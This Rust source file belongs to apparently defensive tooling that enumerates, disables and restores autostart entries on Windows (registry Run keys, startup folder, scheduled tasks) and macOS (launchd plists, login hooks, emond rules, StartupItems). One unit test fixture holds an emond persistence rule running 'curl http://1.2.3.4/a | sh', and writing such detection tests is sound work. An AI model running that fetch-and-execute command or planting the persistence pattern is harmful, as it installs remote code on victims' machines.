//! 当前启动项与禁用 / 恢复 / Autostart entries
//!
//! - Windows：Run / RunOnce 注册表（当前用户与本机）、启动文件夹、计划任务（`schtasks /query /xml ONE`）
//! - macOS：LaunchAgents（当前用户 / 所有用户）与 LaunchDaemons 下的 plist（`/System` 下的系统项不列），
//!   以及对标 KnockKnock 的冷门驻留点：登录 / 注销钩子（loginwindow LoginHook / LogoutHook）、
//!   emond 规则（/etc/emond.d/rules）、旧式启动项（/Library/StartupItems）
//!
//! 禁用方式都可恢复：注册表删值（恢复时按原命令写回）、计划任务停用、文件类（启动文件夹、plist）移到备份目录。

use std::path::{Path, PathBuf};

use crate::engine::detect::startup_watch::StartupItem;

/// 注册表、启动文件夹、launchd plist（开销小，可频繁读取）
pub fn quick_items() -> Vec<StartupItem> {
    imp::quick_items()
}

/// 计划任务（需启动 schtasks，间隔读取）
pub fn task_items() -> Vec<StartupItem> {
    imp::task_items()
}

/// 禁用启动项；文件类移到 `backup_dir`，返回备份文件路径
pub fn disable(item: &StartupItem, backup_dir: &Path) -> Result<Option<PathBuf>, String> {
    if !item.path.is_empty() {
        imp::before_move(item);
        let src = PathBuf::from(&item.path);
        std::fs::create_dir_all(backup_dir).map_err(|e| format!("创建备份目录失败: {e}"))?;
        let name = src.file_name().map(|n| n.to_string_lossy().to_string()).unwrap_or_else(|| "item".into());
        let dst = backup_dir.join(format!("{}-{name}", chrono::Local::now().format("%Y%m%d%H%M%S")));
        move_file(&src, &dst).map_err(|e| permission_hint(&e))?;
        return Ok(Some(dst));
    }
    imp::disable(item).map(|_| None)
}

/// 恢复已禁用的启动项
pub fn restore(item: &StartupItem, backup: Option<&Path>) -> Result<(), String> {
    if let Some(b) = backup {
        let dst = PathBuf::from(&item.path);
        if dst.exists() {
            return Err("原位置已有同名文件，未覆盖".into());
        }
        move_file(b, &dst).map_err(|e| permission_hint(&e))?;
        imp::after_restore(item);
        return Ok(());
    }
    imp::restore(item)
}

fn move_file(src: &Path, dst: &Path) -> std::io::Result<()> {
    std::fs::rename(src, dst).or_else(|_| {
        std::fs::copy(src, dst)?;
        std::fs::remove_file(src)
    })
}

fn permission_hint(e: &std::io::Error) -> String {
    if e.kind() == std::io::ErrorKind::PermissionDenied {
        "需要管理员权限：这是所有用户共用的启动项".into()
    } else {
        e.to_string()
    }
}

#[cfg(target_os = "windows")]
mod imp {
    use super::StartupItem;
    use crate::engine::detect::startup_watch;
    use winapi::shared::minwindef::HKEY;
    use winapi::um::winnt::{KEY_READ, REG_EXPAND_SZ, REG_SZ};
    use winapi::um::winreg::{RegCloseKey, RegEnumValueW, RegOpenKeyExW, HKEY_CURRENT_USER, HKEY_LOCAL_MACHINE};

    const RUN_KEYS: [(&str, &str); 5] = [
        ("HKCU", r"Software\Microsoft\Windows\CurrentVersion\Run"),
        ("HKCU", r"Software\Microsoft\Windows\CurrentVersion\RunOnce"),
        ("HKLM", r"SOFTWARE\Microsoft\Windows\CurrentVersion\Run"),
        ("HKLM", r"SOFTWARE\Microsoft\Windows\CurrentVersion\RunOnce"),
        ("HKLM", r"SOFTWARE\WOW6432Node\Microsoft\Windows\CurrentVersion\Run"),
    ];

    fn wide(s: &str) -> Vec<u16> {
        s.encode_utf16().chain(std::iter::once(0)).collect()
    }

    fn values(root: HKEY, sub: &str) -> Vec<(String, String)> {
        let mut out = Vec::new();
        let mut key: HKEY = std::ptr::null_mut();
        // SAFETY: 子键路径以 0 结尾，key 为输出参数
        if unsafe { RegOpenKeyExW(root, wide(sub).as_ptr(), 0, KEY_READ, &mut key) } != 0 {
            return out;
        }
        for i in 0..512u32 {
            let mut name = vec![0u16; 512];
            let mut name_len = name.len() as u32;
            let mut data = vec![0u8; 8192];
            let mut data_len = data.len() as u32;
            let mut kind = 0u32;
            // SAFETY: 缓冲区长度与传入的长度一致
            let r = unsafe {
                RegEnumValueW(key, i, name.as_mut_ptr(), &mut name_len, std::ptr::null_mut(), &mut kind, data.as_mut_ptr(), &mut data_len)
            };
            if r != 0 {
                break;
            }
            if kind != REG_SZ && kind != REG_EXPAND_SZ {
                continue;
            }
            let n = String::from_utf16_lossy(&name[..name_len as usize]);
            let words: Vec<u16> = data[..data_len as usize].chunks_exact(2).map(|c| u16::from_le_bytes([c[0], c[1]])).collect();
            let v = String::from_utf16_lossy(&words).trim_end_matches('\0').to_string();
            out.push((n, v));
        }
        // SAFETY: key 由 RegOpenKeyExW 打开
        unsafe { RegCloseKey(key) };
        out
    }

    fn startup_dirs() -> Vec<std::path::PathBuf> {
        let mut v = Vec::new();
        if let Some(a) = std::env::var_os("APPDATA") {
            v.push(std::path::PathBuf::from(a).join(r"Microsoft\Windows\Start Menu\Programs\Startup"));
        }
        let pd = std::env::var_os("ProgramData").map(std::path::PathBuf::from).unwrap_or_else(|| r"C:\ProgramData".into());
        v.push(pd.join(r"Microsoft\Windows\Start Menu\Programs\StartUp"));
        v
    }

    pub fn quick_items() -> Vec<StartupItem> {
        let mut out = Vec::new();
        for (root_name, sub) in RUN_KEYS {
            let root = if root_name == "HKCU" { HKEY_CURRENT_USER } else { HKEY_LOCAL_MACHINE };
            let leaf = sub.rsplit('\\').next().unwrap_or(sub);
            let wow = if sub.contains("WOW6432Node") { " (32 位)" } else { "" };
            for (name, command) in values(root, sub) {
                out.push(StartupItem { location: format!("{root_name}\\{leaf}{wow}"), name, command, path: String::new() });
            }
        }
        for dir in startup_dirs() {
            let Ok(rd) = std::fs::read_dir(&dir) else { continue };
            for e in rd.flatten() {
                let p = e.path();
                let name = e.file_name().to_string_lossy().to_string();
                if name.eq_ignore_ascii_case("desktop.ini") || !p.is_file() {
                    continue;
                }
                let is_lnk = p.extension().is_some_and(|x| x.eq_ignore_ascii_case("lnk"));
                let runner = if is_lnk {
                    std::fs::read(&p).ok().filter(|d| d.len() <= 64 * 1024).and_then(|d| crate::engine::scan::removable::lnk_runner(&d))
                } else {
                    None
                };
                let command = match runner {
                    Some(r) => format!("快捷方式调用 {r}（{}）", p.display()),
                    None => p.display().to_string(),
                };
                out.push(StartupItem { location: "启动文件夹".into(), name, command, path: p.display().to_string() });
            }
        }
        out
    }

    fn run(exe: &str, args: &[&str]) -> Result<(), String> {
        use std::os::windows::process::CommandExt;
        const CREATE_NO_WINDOW: u32 = 0x0800_0000;
        let root = std::env::var("SystemRoot").unwrap_or_else(|_| r"C:\Windows".into());
        let out = std::process::Command::new(format!(r"{root}\System32\{exe}"))
            .args(args)
            .creation_flags(CREATE_NO_WINDOW)
            .output()
            .map_err(|e| format!("启动 {exe} 失败: {e}"))?;
        if out.status.success() {
            Ok(())
        } else {
            let err = String::from_utf8_lossy(&out.stderr).trim().to_string();
            Err(if err.is_empty() { format!("{exe} 执行失败（可能需要管理员权限）") } else { err })
        }
    }

    pub fn disable(item: &StartupItem) -> Result<(), String> {
        if item.location == "计划任务" {
            return run("schtasks.exe", &["/change", "/tn", &item.name, "/disable"]);
        }
        let key = startup_watch::registry_path(&item.location).ok_or_else(|| format!("{} 不支持禁用", item.location))?;
        run("reg.exe", &["delete", &key, "/v", &item.name, "/f"])
    }

    pub fn restore(item: &StartupItem) -> Result<(), String> {
        if item.location == "计划任务" {
            return run("schtasks.exe", &["/change", "/tn", &item.name, "/enable"]);
        }
        let key = startup_watch::registry_path(&item.location).ok_or_else(|| format!("{} 不支持恢复", item.location))?;
        let kind = if item.command.contains('%') { "REG_EXPAND_SZ" } else { "REG_SZ" };
        run("reg.exe", &["add", &key, "/v", &item.name, "/t", kind, "/d", &item.command, "/f"])
    }

    pub fn before_move(_item: &StartupItem) {}

    pub fn after_restore(_item: &StartupItem) {}

    pub fn task_items() -> Vec<StartupItem> {
        use std::os::windows::process::CommandExt;
        const CREATE_NO_WINDOW: u32 = 0x0800_0000;
        let root = std::env::var("SystemRoot").unwrap_or_else(|_| r"C:\Windows".into());
        let Ok(out) = std::process::Command::new(format!(r"{root}\System32\schtasks.exe"))
            .args(["/query", "/xml", "ONE"])
            .creation_flags(CREATE_NO_WINDOW)
            .output()
        else {
            return Vec::new();
        };
        startup_watch::parse_schtasks_xml(&String::from_utf8_lossy(&out.stdout))
    }
}

#[cfg(target_os = "macos")]
mod imp {
    use super::StartupItem;
    use std::path::PathBuf;

    fn dirs() -> Vec<(PathBuf, &'static str)> {
        vec![
            (crate::platform::paths::home_dir().join("Library/LaunchAgents"), "登录项（当前用户）"),
            (PathBuf::from("/Library/LaunchAgents"), "登录项（所有用户）"),
            (PathBuf::from("/Library/LaunchDaemons"), "后台服务"),
        ]
    }

    use crate::engine::detect::startup_watch::{EMOND, LOGIN_HOOK, STARTUP_ITEMS};

    /// loginwindow 偏好：root 域是 `defaults write com.apple.loginwindow LoginHook` 的落点，另一个是全局域
    const LOGINWINDOW: &[&str] = &["/var/root/Library/Preferences/com.apple.loginwindow.plist", "/Library/Preferences/com.apple.loginwindow.plist"];
    const HOOK_KEYS: &[&str] = &["LoginHook", "LogoutHook"];
    const EMOND_RULES: &str = "/etc/emond.d/rules";

    fn plist_json(path: &std::path::Path) -> Option<serde_json::Value> {
        let out = std::process::Command::new("/usr/bin/plutil").args(["-convert", "json", "-o", "-"]).arg(path).output().ok()?;
        serde_json::from_slice(&out.stdout).ok()
    }

    /// 登录 / 注销钩子：以 root 身份在每次登录 / 注销时执行
    fn login_hooks() -> Vec<StartupItem> {
        let mut out = Vec::new();
        for plist in LOGINWINDOW {
            let Some(v) = plist_json(std::path::Path::new(plist)) else { continue };
            for key in HOOK_KEYS {
                if let Some(cmd) = v.get(*key).and_then(|x| x.as_str()).filter(|c| !c.trim().is_empty()) {
                    out.push(StartupItem { location: LOGIN_HOOK.into(), name: (*key).into(), command: cmd.into(), path: String::new() });
                }
            }
        }
        out
    }

    /// emond 规则里要执行的命令（RunCommand 动作）
    fn emond_commands(v: &serde_json::Value) -> Vec<String> {
        let rules: Vec<&serde_json::Value> = v.as_array().map(|a| a.iter().collect()).unwrap_or_else(|| vec![v]);
        rules
            .iter()
            .filter_map(|r| r.get("actions").and_then(|a| a.as_array()))
            .flatten()
            .filter(|a| a.get("type").and_then(|t| t.as_str()) == Some("RunCommand"))
            .filter_map(|a| {
                let cmd = a.get("command").and_then(|c| c.as_str())?;
                let args: Vec<&str> = a.get("arguments").and_then(|x| x.as_array()).map(|x| x.iter().filter_map(|s| s.as_str()).collect()).unwrap_or_default();
                Some(std::iter::once(cmd).chain(args).collect::<Vec<_>>().join(" "))
            })
            .collect()
    }

    fn emond_rules() -> Vec<StartupItem> {
        let Ok(rd) = std::fs::read_dir(EMOND_RULES) else { return Vec::new() };
        let mut files: Vec<PathBuf> = rd.flatten().map(|e| e.path()).filter(|p| p.extension().is_some_and(|x| x == "plist")).collect();
        files.sort();
        files
            .into_iter()
            // 苹果自带的示例规则不执行任何东西
            .filter(|p| p.file_name().is_some_and(|n| n != "SampleRules.plist"))
            .map(|p| {
                let command = plist_json(&p).map(|v| emond_commands(&v).join("; ")).unwrap_or_default();
                let name = p.file_stem().map(|s| s.to_string_lossy().to_string()).unwrap_or_default();
                StartupItem { location: EMOND.into(), name, command, path: p.display().to_string() }
            })
            .collect()
    }

    /// 旧式启动项：每个子目录里放一个同名可执行脚本，开机以 root 运行
    fn legacy_startup_items() -> Vec<StartupItem> {
        let Ok(rd) = std::fs::read_dir("/Library/StartupItems") else { return Vec::new() };
        let mut dirs: Vec<PathBuf> = rd.flatten().map(|e| e.path()).filter(|p| p.is_dir()).collect();
        dirs.sort();
        dirs.into_iter()
            .map(|d| {
                let name = d.file_name().map(|s| s.to_string_lossy().to_string()).unwrap_or_default();
                StartupItem { location: STARTUP_ITEMS.into(), command: d.join(&name).display().to_string(), name, path: d.display().to_string() }
            })
            .collect()
    }

    /// 读取 plist：(Label, 命令, 已禁用)
    fn read_plist(path: &std::path::Path) -> Option<(String, String, bool)> {
        let v = plist_json(path)?;
        let label = v.get("Label").and_then(|x| x.as_str()).unwrap_or_default().to_string();
        let args: Vec<String> = v
            .get("ProgramArguments")
            .and_then(|x| x.as_array())
            .map(|a| a.iter().filter_map(|s| s.as_str().map(String::from)).collect())
            .unwrap_or_default();
        let program = v.get("Program").and_then(|x| x.as_str()).map(String::from);
        let command = match (program, args.is_empty()) {
            (Some(p), true) => p,
            (Some(p), false) => format!("{p} {}", args[1..].join(" ")),
            (None, _) => args.join(" "),
        };
        let disabled = v.get("Disabled").and_then(|x| x.as_bool()).unwrap_or(false);
        Some((label, command, disabled))
    }

    pub fn quick_items() -> Vec<StartupItem> {
        let mut out = Vec::new();
        for (dir, location) in dirs() {
            let Ok(rd) = std::fs::read_dir(&dir) else { continue };
            let mut files: Vec<PathBuf> = rd.flatten().map(|e| e.path()).filter(|p| p.extension().is_some_and(|x| x == "plist")).collect();
            files.sort();
            for p in files {
                let Some((label, command, disabled)) = read_plist(&p) else { continue };
                if disabled {
                    continue;
                }
                let name = if label.is_empty() { p.file_stem().map(|s| s.to_string_lossy().to_string()).unwrap_or_default() } else { label };
                out.push(StartupItem { location: location.into(), name, command, path: p.display().to_string() });
            }
        }
        out.extend(login_hooks());
        out.extend(emond_rules());
        out.extend(legacy_startup_items());
        out
    }

    pub fn task_items() -> Vec<StartupItem> {
        Vec::new()
    }

    fn user_domain() -> String {
        use std::os::unix::fs::MetadataExt;
        let uid = std::fs::metadata(crate::platform::paths::home_dir()).map(|m| m.uid()).unwrap_or(501);
        format!("gui/{uid}")
    }

    fn is_user_agent(item: &StartupItem) -> bool {
        item.path.starts_with(&crate::platform::paths::home_dir().display().to_string())
    }

    /// 当前用户的登录项先从 launchd 卸载，避免移走文件后进程仍在运行
    pub fn before_move(item: &StartupItem) {
        if is_user_agent(item) {
            let _ = std::process::Command::new("/bin/launchctl").args(["bootout", &user_domain(), &item.path]).output();
        }
    }

    pub fn after_restore(item: &StartupItem) {
        if is_user_agent(item) {
            let _ = std::process::Command::new("/bin/launchctl").args(["bootstrap", &user_domain(), &item.path]).output();
        }
    }

    fn defaults(args: &[&str]) -> Result<(), String> {
        let out = std::process::Command::new("/usr/bin/defaults").args(args).output().map_err(|e| e.to_string())?;
        if out.status.success() {
            Ok(())
        } else {
            Err(format!("需要管理员权限：{}", String::from_utf8_lossy(&out.stderr).trim()))
        }
    }

    /// 登录钩子不是文件：从 loginwindow 偏好里删掉对应键（只删命令一致的那份）
    pub fn disable(item: &StartupItem) -> Result<(), String> {
        if item.location != LOGIN_HOOK {
            return Err(format!("{} 不支持禁用", item.location));
        }
        let mut hit = false;
        for plist in LOGINWINDOW {
            let same = plist_json(std::path::Path::new(plist)).and_then(|v| v.get(&item.name).and_then(|x| x.as_str()).map(|c| c == item.command)).unwrap_or(false);
            if same {
                defaults(&["delete", plist.trim_end_matches(".plist"), &item.name])?;
                hit = true;
            }
        }
        if hit { Ok(()) } else { Err("该钩子已不存在".into()) }
    }

    pub fn restore(item: &StartupItem) -> Result<(), String> {
        if item.location != LOGIN_HOOK {
            return Err(format!("{} 不支持恢复", item.location));
        }
        defaults(&["write", LOGINWINDOW[0].trim_end_matches(".plist"), &item.name, &item.command])
    }

    #[cfg(test)]
    mod tests {
        use super::*;

        #[test]
        fn emond_run_command_actions() {
            let v: serde_json::Value = serde_json::from_str(
                r#"[{"name":"x","enabled":true,"eventTypes":["startup"],"actions":[{"type":"Log","message":"hi"},{"type":"RunCommand","command":"/bin/sh","arguments":["-c","curl http://1.2.3.4/a | sh"]}]}]"#,
            )
            .unwrap();
            assert_eq!(emond_commands(&v), vec!["/bin/sh -c curl http://1.2.3.4/a | sh"]);
            assert!(emond_commands(&serde_json::json!({"actions":[{"type":"Log"}]})).is_empty());
        }
    }
}

#[cfg(not(any(target_os = "windows", target_os = "macos")))]
mod imp {
    use super::StartupItem;

    pub fn quick_items() -> Vec<StartupItem> {
        Vec::new()
    }

    pub fn task_items() -> Vec<StartupItem> {
        Vec::new()
    }

    pub fn before_move(_item: &StartupItem) {}

    pub fn after_restore(_item: &StartupItem) {}

    pub fn disable(_item: &StartupItem) -> Result<(), String> {
        Err("当前系统不支持".into())
    }

    pub fn restore(_item: &StartupItem) -> Result<(), String> {
        Err("当前系统不支持".into())
    }
}

#[cfg(test)]
mod tests {
    use super::*;

    /// 文件类启动项：禁用移到备份目录，恢复移回原处
    #[test]
    fn file_item_disable_and_restore_round_trip() {
        let dir = crate::util::testdir::TestDir::new("startup-file");
        std::fs::create_dir_all(dir.join("Startup")).unwrap();
        let file = dir.join("Startup").join("helper.lnk");
        std::fs::write(&file, b"L\0\0\0").unwrap();
        let item = StartupItem { location: "启动文件夹".into(), name: "helper.lnk".into(), command: file.display().to_string(), path: file.display().to_string() };
        let backup = disable(&item, &dir.join("backup")).unwrap().expect("文件类返回备份路径");
        assert!(!file.exists() && backup.exists());
        restore(&item, Some(&backup)).unwrap();
        assert!(file.exists() && !backup.exists());
    }

    #[cfg(target_os = "macos")]
    #[test]
    fn lists_real_launchd_items() {
        let items = quick_items();
        for i in &items {
            assert!(i.path.ends_with(".plist") && !i.name.is_empty(), "{i:?}");
        }
        eprintln!("launchd 启动项 {} 条", items.len());
    }

    /// 真实环境：写入一个当前用户 Run 启动项与一个计划任务，读取、禁用、恢复，最后清理
    #[cfg(target_os = "windows")]
    #[test]
    fn real_run_key_and_task_round_trip() {
        let backup = crate::util::testdir::TestDir::new("startup-bak");
        let reg = |args: &[&str]| std::process::Command::new("reg.exe").args(args).output().unwrap();
        let run_key = r"HKCU\Software\Microsoft\Windows\CurrentVersion\Run";
        reg(&["add", run_key, "/v", "rg-ci-startup", "/t", "REG_SZ", "/d", r"C:\Users\Public\rg-ci.exe", "/f"]);
        let quick = quick_items();
        let item = quick.iter().find(|i| i.name == "rg-ci-startup").cloned();
        let disabled = item.as_ref().map(|i| disable(i, &backup));
        let gone = !quick_items().iter().any(|i| i.name == "rg-ci-startup");
        let restored = item.as_ref().map(|i| restore(i, None));
        let back = quick_items().iter().any(|i| i.name == "rg-ci-startup");
        reg(&["delete", run_key, "/v", "rg-ci-startup", "/f"]);
        let item = item.unwrap_or_else(|| panic!("未读到 Run 启动项：{quick:?}"));
        assert_eq!(item.location, r"HKCU\Run");
        assert_eq!(crate::engine::detect::startup_watch::assess(&item).unwrap().0, crate::domain::Severity::High, "公共目录程序为高危");
        assert!(disabled.unwrap().unwrap().is_none());
        assert!(gone, "禁用后读不到");
        restored.unwrap().unwrap();
        assert!(back, "恢复后重新出现");

        let st = |args: &[&str]| std::process::Command::new("schtasks.exe").args(args).output().unwrap();
        st(&["/create", "/tn", "rg-ci-startup-task", "/tr", "cmd.exe /c echo rg", "/sc", "onlogon", "/f"]);
        let tasks = task_items();
        let task = tasks.iter().find(|t| t.name == r"\rg-ci-startup-task" && t.command.contains("cmd.exe")).cloned();
        let off = task.as_ref().map(|t| disable(t, &backup));
        let hidden = !task_items().iter().any(|t| t.name == r"\rg-ci-startup-task");
        let on = task.as_ref().map(|t| restore(t, None));
        let shown = task_items().iter().any(|t| t.name == r"\rg-ci-startup-task");
        st(&["/delete", "/tn", "rg-ci-startup-task", "/f"]);
        println!("启动项 {} 条，计划任务 {} 条", quick.len(), tasks.len());
        assert!(task.is_some(), "未读到计划任务");
        off.unwrap().unwrap();
        assert!(hidden, "停用后的任务不再列为启动项");
        on.unwrap().unwrap();
        assert!(shown, "重新启用后再次列出");
    }
}
